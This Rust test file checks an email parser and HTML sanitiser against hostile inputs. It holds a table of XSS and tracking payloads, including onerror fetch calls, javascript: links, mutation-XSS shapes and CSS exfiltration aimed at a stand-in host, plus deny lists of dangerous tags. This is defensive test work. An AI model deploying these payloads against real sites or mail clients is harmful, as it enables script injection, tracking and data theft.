//! Corpus test (plan Phase 1 acceptance: "fixture corpus parses without
//! panics"). Every `.eml` fixture and a set of programmatically generated
//! hostile inputs are fed to `parse`; none may panic, and the known-malicious
//! samples must be neutralised.
#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::panic,
    clippy::cast_possible_truncation,
    clippy::indexing_slicing,
    clippy::case_sensitive_file_extension_comparisons,
    clippy::format_push_string
)]

use std::collections::HashSet;
use std::path::PathBuf;

use posthutch_mime::{parse, sanitize_html, Limits, MimeError, ParseOptions};

fn fixtures_dir() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../tests/fixtures/eml")
}

fn read(name: &str) -> Vec<u8> {
    std::fs::read(fixtures_dir().join(name)).expect("fixture should exist")
}

/// Every fixture must parse to a `Result` without panicking.
#[test]
fn all_fixtures_parse_without_panic() {
    let mut count = 0;
    for entry in std::fs::read_dir(fixtures_dir()).expect("fixtures dir") {
        let path = entry.unwrap().path();
        if path.extension().and_then(|e| e.to_str()) != Some("eml") {
            continue;
        }
        let bytes = std::fs::read(&path).unwrap();
        // Must not panic; Ok or Err are both acceptable.
        let _ = parse(&bytes, &ParseOptions::default());
        count += 1;
    }
    assert!(
        count >= 7,
        "expected the fixture corpus, found {count} files"
    );
}

#[test]
fn simple_message_fields() {
    let msg = parse(&read("simple.eml"), &ParseOptions::default()).unwrap();
    assert_eq!(msg.envelope.subject.as_deref(), Some("Lunch?"));
    assert_eq!(
        msg.envelope.from.first().unwrap().address,
        "alice@example.com"
    );
    assert!(msg.text_body.unwrap().contains("lunch tomorrow"));
}

#[test]
fn rfc2047_headers_are_decoded() {
    let msg = parse(&read("rfc2047_intl.eml"), &ParseOptions::default()).unwrap();
    assert_eq!(msg.envelope.subject.as_deref(), Some("Café ☕ réunion"));
    assert_eq!(
        msg.envelope.from.first().unwrap().name.as_deref(),
        Some("Jörg Müller")
    );
}

#[test]
fn xss_html_is_neutralised() {
    let msg = parse(&read("html_with_xss.eml"), &ParseOptions::default()).unwrap();
    let html = msg.html.expect("has html body").into_string();

    // Dangerous constructs gone.
    for needle in [
        "script",
        "onclick",
        "javascript:",
        "iframe",
        "refresh",
        "<style",
        "<form",
        "<svg",
        "<input",
        "evil.example/leak",
        "evil.example/frame",
        "steal()",
    ] {
        assert!(
            !html.contains(needle),
            "sanitised HTML still contains {needle:?}:\n{html}"
        );
    }

    // The legitimate https link survives (with a safe rel).
    assert!(html.contains("https://safe.example/ok"));
    assert!(html.contains("noopener"));

    // Remote tracking image blocked and counted.
    assert!(!html.contains("evil.example/pixel.gif"));
    assert_eq!(msg.render_stats.blocked_remote_resources, 1);
    assert!(!msg.render_stats.remote_allowed);
}

#[test]
fn inline_cid_image_is_kept_unknown_cid_dropped() {
    let msg = parse(&read("inline_cid_image.eml"), &ParseOptions::default()).unwrap();
    let html = msg.html.as_ref().expect("has html").as_str();
    assert!(html.contains("cid:logo@xmail"), "known inline image kept");
    assert!(!html.contains("not-a-real-part"), "unknown cid dropped");

    // The inline part was decoded.
    let inline: Vec<_> = msg.inline_parts().collect();
    assert_eq!(inline.len(), 1);
    assert_eq!(inline[0].content_type, "image/png");
    assert_eq!(inline[0].content_id.as_deref(), Some("logo@xmail"));
    assert!(inline[0].is_inline);
}

#[test]
fn attachment_filename_is_sanitised() {
    let msg = parse(&read("attachment_bidi_name.eml"), &ParseOptions::default()).unwrap();
    let att = msg.downloadable().next().expect("has an attachment");
    let name = att.filename.as_deref().expect("has a filename");
    // The bidi RLO override is stripped, revealing the true .exe extension.
    assert!(
        !name.contains('\u{202E}'),
        "bidi override must be removed: {name:?}"
    );
    assert!(name.ends_with(".exe"));
    assert_eq!(att.content_type, "application/octet-stream");
}

#[test]
fn opt_in_allows_remote_images() {
    let opts = ParseOptions {
        allow_remote_content: true,
        ..ParseOptions::default()
    };
    let msg = parse(&read("html_with_xss.eml"), &opts).unwrap();
    let html = msg.html.unwrap().into_string();
    // With remote allowed, the image URL survives; scripts are STILL gone.
    assert!(html.contains("evil.example/pixel.gif"));
    assert!(!html.contains("script"));
    assert_eq!(msg.render_stats.blocked_remote_resources, 0);
    assert!(msg.render_stats.remote_allowed);
}

// ---- Programmatically generated hostile inputs ----

#[test]
fn deeply_nested_multipart_is_rejected_not_overflowed() {
    // Build 500 nested multiparts — far beyond the depth limit.
    let depth = 500;
    let boundary = |i: usize| format!("b{i}");
    let mut body = String::from("From: a@x\nSubject: deep\nMIME-Version: 1.0\n");
    body.push_str(&format!(
        "Content-Type: multipart/mixed; boundary=\"{}\"\n\n",
        boundary(0)
    ));
    for i in 0..depth {
        body.push_str(&format!("--{}\n", boundary(i)));
        body.push_str(&format!(
            "Content-Type: multipart/mixed; boundary=\"{}\"\n\n",
            boundary(i + 1)
        ));
    }
    body.push_str(&format!(
        "--{}\nContent-Type: text/plain\n\nhi\n",
        boundary(depth)
    ));

    // Must return an error (TooDeep is expected), never panic or
    // stack-overflow. Any rejection is acceptable.
    assert!(
        parse(body.as_bytes(), &ParseOptions::default()).is_err(),
        "deeply nested MIME should have been rejected"
    );
}

#[test]
fn oversize_message_is_rejected() {
    let opts = ParseOptions {
        limits: Limits {
            max_message_bytes: 1024,
            ..Limits::default()
        },
        ..ParseOptions::default()
    };
    let big = vec![b'a'; 4096];
    assert!(matches!(
        parse(&big, &opts),
        Err(MimeError::MessageTooLarge { .. })
    ));
}

#[test]
fn random_garbage_never_panics() {
    // A deterministic pseudo-random sweep of byte soup.
    let mut state = 0x1234_5678_u32;
    for _ in 0..2000 {
        let len = (state % 512) as usize;
        let mut buf = Vec::with_capacity(len);
        for _ in 0..len {
            state = state.wrapping_mul(1_664_525).wrapping_add(1_013_904_223);
            buf.push((state >> 16) as u8);
        }
        let _ = parse(&buf, &ParseOptions::default());
    }
}

#[test]
fn sanitizer_never_panics_on_html_soup() {
    let cids = HashSet::new();
    let samples = [
        "<<<<<<",
        "<img src=",
        "<a href=\"\0javascript:\talert(1)\">x</a>",
        "<script<script>>alert(1)</script>",
        "<svg/onload=alert(1)>",
        "<img src=x onerror=alert(1)>",
        "<style>@import 'https://evil/x'</style>",
        "&#x6a;avascript:alert(1)",
    ];
    for s in samples {
        let (_, _) = sanitize_html(s, &cids, false);
        let (_, _) = sanitize_html(s, &cids, true);
    }
}

/// Phase 8 #6 (plan, Section 9.5): the XSS and tracking corpus — OWASP
/// filter-evasion patterns and known mail-client CVE classes. Every vector
/// points only at `trk.invalid`; with remote content off nothing that can
/// load, navigate, run, or style may survive, and the tracking host may not
/// appear inside any tag of the output (as text it is inert: the serialiser
/// escapes `<`, so every `<` in the output opens a real tag). The blocked
/// count covers the remote `<img src>`s.
#[test]
#[allow(clippy::too_many_lines)] // one table of vectors
fn xss_and_tracking_corpus_leaves_no_loadable_reference() {
    const VECTORS: &[(&str, &str)] = &[
        // Script execution.
        (
            "script",
            r#"<script src="https://trk.invalid/a.js"></script>"#,
        ),
        (
            "img onerror",
            r#"<img src=x onerror="fetch('https://trk.invalid/e')">"#,
        ),
        (
            "svg onload",
            r#"<svg onload="location='https://trk.invalid/s'"></svg>"#,
        ),
        (
            "svg use",
            r#"<svg><use href="https://trk.invalid/sprite.svg#x"></use><use xlink:href="https://trk.invalid/x.svg#y"/></svg>"#,
        ),
        (
            "svg image",
            r#"<svg><image href="https://trk.invalid/i.png"/></svg>"#,
        ),
        (
            "svg foreignObject",
            r#"<svg><foreignObject><iframe src="https://trk.invalid/f"></iframe></foreignObject></svg>"#,
        ),
        (
            "math href",
            r#"<math href="https://trk.invalid/m">x</math>"#,
        ),
        (
            "javascript href",
            r#"<a href="javascript:fetch('https://trk.invalid/j')">x</a>"#,
        ),
        (
            "entity javascript",
            r#"<a href="jav&#x09;ascript:fetch('https://trk.invalid/k')">x</a>"#,
        ),
        (
            "vbscript",
            r#"<a href="vbscript:msgbox('https://trk.invalid/v')">x</a>"#,
        ),
        (
            "data html link",
            r#"<a href="data:text/html,<script>fetch('https://trk.invalid/d')</script>">x</a>"#,
        ),
        (
            "data html img",
            r#"<img src="data:text/html;base64,PHNjcmlwdD5mZXRjaCgnaHR0cHM6Ly90cmsuaW52YWxpZC9iJyk8L3NjcmlwdD4=">"#,
        ),
        (
            "data svg img",
            r#"<img src="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg'><image href='https://trk.invalid/sv'/></svg>">"#,
        ),
        (
            "template",
            r#"<template><img src="https://trk.invalid/t"></template>"#,
        ),
        (
            "noscript",
            r#"<noscript><img src="https://trk.invalid/n"></noscript>"#,
        ),
        // Frames and embedded documents.
        (
            "iframe",
            r#"<iframe src="https://trk.invalid/if"></iframe>"#,
        ),
        (
            "nested iframes",
            r#"<iframe srcdoc="<iframe src='https://trk.invalid/nest'></iframe>"><iframe src="https://trk.invalid/in"></iframe></iframe>"#,
        ),
        (
            "frameset",
            r#"<frameset><frame src="https://trk.invalid/fr"></frameset>"#,
        ),
        (
            "object",
            r#"<object data="https://trk.invalid/o"></object>"#,
        ),
        ("embed", r#"<embed src="https://trk.invalid/em">"#),
        (
            "applet",
            r#"<applet codebase="https://trk.invalid/ap"></applet>"#,
        ),
        ("portal", r#"<portal src="https://trk.invalid/p"></portal>"#),
        // Navigation and document-level tricks.
        (
            "meta refresh",
            r#"<meta http-equiv="refresh" content="0;url=https://trk.invalid/r">"#,
        ),
        (
            "meta csp override",
            r#"<meta http-equiv="Content-Security-Policy" content="default-src https://trk.invalid">"#,
        ),
        (
            "base",
            r#"<base href="https://trk.invalid/"><img src="pixel.gif">"#,
        ),
        (
            "form",
            r#"<form action="https://trk.invalid/form"><input type="image" src="https://trk.invalid/fi"><button formaction="https://trk.invalid/fa">b</button></form>"#,
        ),
        (
            "a ping",
            r#"<a href="https://ok.example/" ping="https://trk.invalid/ping">x</a>"#,
        ),
        // CSS: exfiltration and remote loads.
        (
            "link stylesheet",
            r#"<link rel="stylesheet" href="https://trk.invalid/s.css">"#,
        ),
        (
            "link prefetch",
            r#"<link rel="prefetch" href="https://trk.invalid/pf"><link rel="dns-prefetch" href="//trk.invalid">"#,
        ),
        (
            "style import",
            r#"<style>@import url("https://trk.invalid/i.css");</style>"#,
        ),
        (
            "style exfil",
            r#"<style>input[value^="a"]{background:url(https://trk.invalid/a)}</style>"#,
        ),
        (
            "style font",
            r"<style>@font-face{font-family:x;src:url(https://trk.invalid/f.woff)}</style>",
        ),
        (
            "style attribute",
            r#"<p style="background-image:url('https://trk.invalid/bg')">x</p>"#,
        ),
        (
            "style attr escape",
            r#"<div style="background:u\72l(https://trk.invalid/esc)">x</div>"#,
        ),
        (
            "background attr",
            r#"<table background="https://trk.invalid/tb"><tr><td background="https://trk.invalid/td">x</td></tr></table>"#,
        ),
        (
            "body background",
            r#"<body background="https://trk.invalid/body">x</body>"#,
        ),
        // Image tracking variants.
        (
            "pixel",
            r#"<img src="https://trk.invalid/p.gif" width="1" height="1">"#,
        ),
        (
            "srcset",
            r#"<img srcset="https://trk.invalid/1x.png 1x, https://trk.invalid/2x.png 2x">"#,
        ),
        (
            "picture",
            r#"<picture><source srcset="https://trk.invalid/src.webp"><img src="cid:unknown@x"></picture>"#,
        ),
        ("protocol-relative", r#"<img src="//trk.invalid/pr.gif">"#),
        (
            "uppercase scheme",
            r#"<img src="HTTPS://trk.invalid/up.gif">"#,
        ),
        (
            "leading space",
            r#"<img src="  https://trk.invalid/sp.gif">"#,
        ),
        (
            "lowsrc dynsrc",
            r#"<img lowsrc="https://trk.invalid/l" dynsrc="https://trk.invalid/d">"#,
        ),
        ("longdesc", r#"<img longdesc="https://trk.invalid/ld">"#),
        (
            "video poster",
            r#"<video poster="https://trk.invalid/v.jpg"><source src="https://trk.invalid/v.mp4"></video>"#,
        ),
        (
            "audio",
            r#"<audio src="https://trk.invalid/a.mp3"></audio>"#,
        ),
        (
            "input image",
            r#"<input type="image" src="https://trk.invalid/ii">"#,
        ),
        (
            "track",
            r#"<video><track src="https://trk.invalid/t.vtt"></video>"#,
        ),
        (
            "object param",
            r#"<object><param name="movie" value="https://trk.invalid/pm"></object>"#,
        ),
        // Parser confusion (mutation XSS shapes).
        (
            "comment breakout",
            r#"<!--<img src="--><img src=x onerror=fetch('https://trk.invalid/c')>-->"#,
        ),
        (
            "noscript mxss",
            r#"<noscript><p title="</noscript><img src=x onerror=fetch('https://trk.invalid/mx')>"></noscript>"#,
        ),
        (
            "svg style mxss",
            r#"<svg></p><style><a id="</style><img src=x onerror=fetch('https://trk.invalid/sm')>">"#,
        ),
        (
            "math mglyph",
            r"<math><mtext><table><mglyph><style><img src=x onerror=fetch('https://trk.invalid/mg')>",
        ),
        (
            "cdata",
            r"<svg><![CDATA[><img src=x onerror=fetch('https://trk.invalid/cd')>]]></svg>",
        ),
        (
            "xml ns",
            r#"<html xmlns:x="https://trk.invalid/ns"><x:script>fetch('https://trk.invalid/xs')</x:script></html>"#,
        ),
    ];
    let mut all = String::new();
    for (name, html) in VECTORS {
        let (out, _) = sanitize_html(html, &HashSet::new(), false);
        let out = out.into_string();
        let lower = tags_only(&out.to_ascii_lowercase());
        assert!(
            !lower.contains("trk.invalid"),
            "{name}: tracking host survived in a tag: {out}"
        );
        for needle in [
            "<script",
            "<style",
            "<iframe",
            "<frame",
            "<object",
            "<embed",
            "<svg",
            "<math",
            "<link",
            "<meta",
            "<base",
            "<form",
            "<input",
            "<video",
            "<audio",
            "<source",
            "<picture",
            "<template",
            "<applet",
            "<portal",
            "<track",
            "<param",
            " on",
            "style=",
            "srcset",
            "background",
            "javascript:",
            "vbscript:",
            "data:text",
            "data:image/svg",
            "ping=",
            "formaction",
            "poster",
            "lowsrc",
            "dynsrc",
            "url(",
            "@import",
        ] {
            assert!(
                !lower.contains(needle),
                "{name}: {needle:?} survived: {out}"
            );
        }
        all.push_str(html);
    }
    // All at once (cross-vector interactions), and the blocked tally only
    // counts what would really load.
    let (out, blocked) = sanitize_html(&all, &HashSet::new(), false);
    assert!(
        !tags_only(out.as_str()).contains("trk.invalid"),
        "{}",
        out.as_str()
    );
    assert!(
        blocked >= 1,
        "remote img src blocked and counted: {blocked}"
    );
    // Each remote <img src> spelling is blocked and counted exactly once.
    for name in ["pixel", "uppercase scheme", "leading space"] {
        let html = VECTORS.iter().find(|(n, _)| *n == name).unwrap().1;
        assert_eq!(sanitize_html(html, &HashSet::new(), false).1, 1, "{name}");
    }

    // With remote content allowed, only plain `<img src>` over http(s) is let
    // through — never a script, frame, style, or form, and never srcset.
    for (name, html) in VECTORS {
        let (out, _) = sanitize_html(html, &HashSet::new(), true);
        let lower = tags_only(&out.as_str().to_ascii_lowercase());
        for needle in [
            "<script",
            "<style",
            "<iframe",
            "<object",
            "<embed",
            "<svg",
            "<link",
            "<meta",
            "<base",
            "<form",
            "srcset",
            "style=",
            "javascript:",
            " on",
            "url(",
            "<source",
        ] {
            assert!(
                !lower.contains(needle),
                "{name} (remote allowed): {needle:?}: {lower}"
            );
        }
        for (attr_at, _) in lower.match_indices("trk.invalid") {
            let before = lower.get(..attr_at).unwrap_or("");
            let attr_start = before.rfind(['"', '\'']).unwrap_or(0);
            let tag_start = before.rfind('<').unwrap_or(0);
            let tag = lower.get(tag_start..attr_start).unwrap_or("");
            assert!(
                tag.starts_with("<img") && tag.trim_end().ends_with("src="),
                "{name} (remote allowed): tracking host outside <img src>: {lower}"
            );
        }
    }
}

/// Only the tags of serialised HTML (`<...>` runs), joined; text is dropped.
fn tags_only(html: &str) -> String {
    let mut out = String::new();
    let mut rest = html;
    while let Some(start) = rest.find('<') {
        let tail = &rest[start..];
        let end = tail.find('>').map_or(tail.len(), |e| e + 1);
        out.push_str(&tail[..end]);
        rest = &tail[end..];
    }
    out
}
